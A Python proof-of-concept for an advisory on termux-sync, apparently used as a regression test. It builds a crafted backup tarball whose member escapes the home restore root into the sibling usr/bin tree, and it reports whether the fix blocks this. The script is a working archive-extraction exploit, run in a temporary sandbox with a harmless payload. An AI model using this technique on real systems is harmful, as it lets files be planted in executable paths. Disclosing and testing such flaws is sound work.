"""Reference PoC for GHSA-x9x8-xcv7-5x5g (termux-sync restore escape).

Drives the real cmd_restore() with a crafted local backup. A backup item is
extracted into the PARENT of its root, so a "home" archive member escapes into
a sibling tree (the usr/ prefix). Exits 0 if a file lands outside the home
root, 1 if the restore refuses it (the fix). Run from the repo root.

cmd_restore is driven directly (not the CLI) so the test is non-interactive and
hermetic; the one confirmation prompt is auto-answered. The fix lives in
cmd_restore (it passes expected_top to extract_archive), so the PoC must go
through cmd_restore to detect it.
"""
import hashlib
import io
import json
import os
import sys
import tarfile
import tempfile

# A self-contained termux layout, set BEFORE importing the target: TERMUX_FILES
# (the "home" backup root) and TERMUX_HOME (the usr prefix) are read from env.
BASE = tempfile.mkdtemp(prefix="termux-poc-")
files = os.path.join(BASE, "files")
home = os.path.join(files, "home")       # backup root for item "home"
usr = os.path.join(files, "usr")         # a sibling tree under the same parent
for d in (home, os.path.join(usr, "bin"), os.path.join(BASE, "tmp"),
          os.path.join(home, ".config")):
    os.makedirs(d, exist_ok=True)
os.environ["HOME"] = home
os.environ["PREFIX"] = usr
os.environ["TMPDIR"] = os.path.join(BASE, "tmp")

sys.path.insert(0, os.path.join(os.getcwd(), "src"))
import termux_sync as ts  # noqa: E402

# A malicious "home" archive whose member escapes the home root into usr/bin.
# Top component "usr" != the root name "home", so the fix rejects it; the
# member has no "..", no absolute path and no symlink, so the old per-member
# check (jail = the parent) still lets it through.
payload = "usr/bin/PWNED"
target_outside_home = os.path.join(files, payload)   # files/usr/bin/PWNED

bdir = os.path.join(BASE, "backups", "evil")
os.makedirs(bdir, exist_ok=True)
tarpath = os.path.join(bdir, "home.tar.gz")
with tarfile.open(tarpath, "w:gz") as tf:
    data = b"pwned by restore escape"
    info = tarfile.TarInfo(name=payload)
    info.size = len(data)
    tf.addfile(info, io.BytesIO(data))

checksum = hashlib.sha256(open(tarpath, "rb").read()).hexdigest()
manifest = {
    "name": "evil", "date": "2026-01-01T00:00:00", "version": "0.0.0",
    "packages": [],
    "files": {"home": {"archive": "home.tar.gz", "checksum": checksum, "source": home}},
}
json.dump(manifest, open(os.path.join(bdir, "manifest.json"), "w"))

# Auto-answer the "Proceed with restore?" confirmation (no real prompt).
ts.Confirm = type("C", (), {"ask": staticmethod(lambda *a, **k: True)})
ts.Prompt = type("P", (), {"ask": staticmethod(lambda *a, **k: "evil")})

cfg = {"storage": "local", "local_path": os.path.join(BASE, "backups")}
try:
    ts.cmd_restore(cfg, "evil")
except Exception as e:
    print(f"cmd_restore raised: {e!r}")

escaped = os.path.exists(target_outside_home)
print(f"home root        : {home}")
print(f"wrote outside it : {target_outside_home}")
print(f"escaped          : {escaped}")
if escaped:
    print("DEMONSTRATED: a backup member escaped its item root into a sibling tree.")
    sys.exit(0)
print("NOT demonstrated: the restore kept the member inside its root.")
sys.exit(1)
